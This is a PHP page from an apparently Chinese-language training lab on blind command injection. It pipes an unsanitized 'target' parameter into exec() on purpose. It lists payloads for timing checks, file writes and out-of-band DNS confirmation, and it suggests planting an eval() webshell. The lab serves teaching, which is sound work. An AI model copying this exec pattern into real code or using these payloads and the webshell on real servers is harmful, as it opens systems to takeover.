<?php
/**
 * 命令执行 · Level 3：无回显（盲执行）
 * 场景：批量导出/巡检任务，命令执行结果被丢弃，只提示「任务已提交」
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$target  = (string) ($_GET['target'] ?? '');
$cmd     = '';
$elapsed = null;

if ($target !== '') {
    // ================== 漏洞点 ==================
    // 命令真正被执行了，但输出被重定向丢弃，页面上看不到任何回显。
    // 攻击者依然可以用「时间差」或「写文件」来验证命令是否执行成功。
    // ============================================
    $cmd = ping_prefix() . $target;
    $t0  = microtime(true);
    // 输出既不回显也不记录，只统计耗时
    exec($cmd . ' 2>&1', $ignored);
    $elapsed = (int) round((microtime(true) - $t0) * 1000);

    lab_log('CMDI-L3', $cmd, "elapsed={$elapsed}ms");
}

lab_header('命令执行 · Level 3：无回显盲执行', '场景：巡检任务提交接口，命令执行结果被丢弃，页面只提示「任务已提交」');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$target = $_GET['target'];
$cmd    = '<?= h(ping_prefix()) ?>' . $target;
exec($cmd . ' 2>&1', $ignored);   // ← 输出被丢弃，但命令真的执行了
echo '任务已提交';</pre>
  <p class="meta">没有回显 ≠ 没有漏洞。盲命令执行依然可用于写文件、反弹 shell、内网探测。</p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <form method="get" class="form">
    <label for="target">巡检目标</label>
    <div class="row">
      <input id="target" type="text" name="target" value="<?= h($target) ?>" placeholder="127.0.0.1" autocomplete="off">
      <button type="submit">提交巡检任务</button>
    </div>
  </form>
  <?php if ($elapsed !== null): ?>
  <p class="meta ok">✔ 任务已提交，耗时 <?= (int) $elapsed ?> ms（服务端实际执行的命令：<code><?= h($cmd) ?></code>）</p>
  <?php endif; ?>
</section>

<?php
$absLog = LAB_ROOT . DIRECTORY_SEPARATOR . 'logs' . DIRECTORY_SEPARATOR . 'poc.txt';
$absLog = str_replace('/', DIRECTORY_SEPARATOR, $absLog);
lab_hint(
    '<p>页面没有任何回显，用两种方式证明命令确实执行了：</p>'
    . '<table class="tbl">'
    . '<tr><th style="width:130px">方式</th><th>payload</th><th>判据</th></tr>'
    . '<tr><td>时间差</td><td><code>127.0.0.1 &amp; ' . h(LAB_WIN ? 'ping -n 8 127.0.0.1' : 'sleep 8') . '</code></td>'
    . '<td>页面耗时从几十毫秒变成 8 秒左右</td></tr>'
    . '<tr><td>写文件</td><td><code>127.0.0.1 &amp; echo pwned &gt; ' . h($absLog) . '</code></td>'
    . '<td>随后访问 <a href="/logs/poc.txt">/logs/poc.txt</a> 看到 pwned</td></tr>'
    . '<tr><td>DNS / HTTP 带外</td><td><code>ping -n 1 你的域名</code></td>'
    . '<td>在自建 DNS 或 Burp Collaborator 上收到请求</td></tr>'
    . '</table>'
    . '<p>注意：<code>&gt;</code> 用于写入文件，Windows 路径直接用反斜杠。</p>'
);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    这一关对应真实渗透中的「回显被吞」场景：日志不返回、接口只回 ok。
    结合 L3 的写文件能力，把 <code>&lt;?php eval($_POST[1]);?&gt;</code> 写进网站目录，就直接拿到 webshell ——
    这也把「命令执行」和接下来的「代码执行」连成了一条链。
  </p>
</section>

<?php lab_footer(); ?>
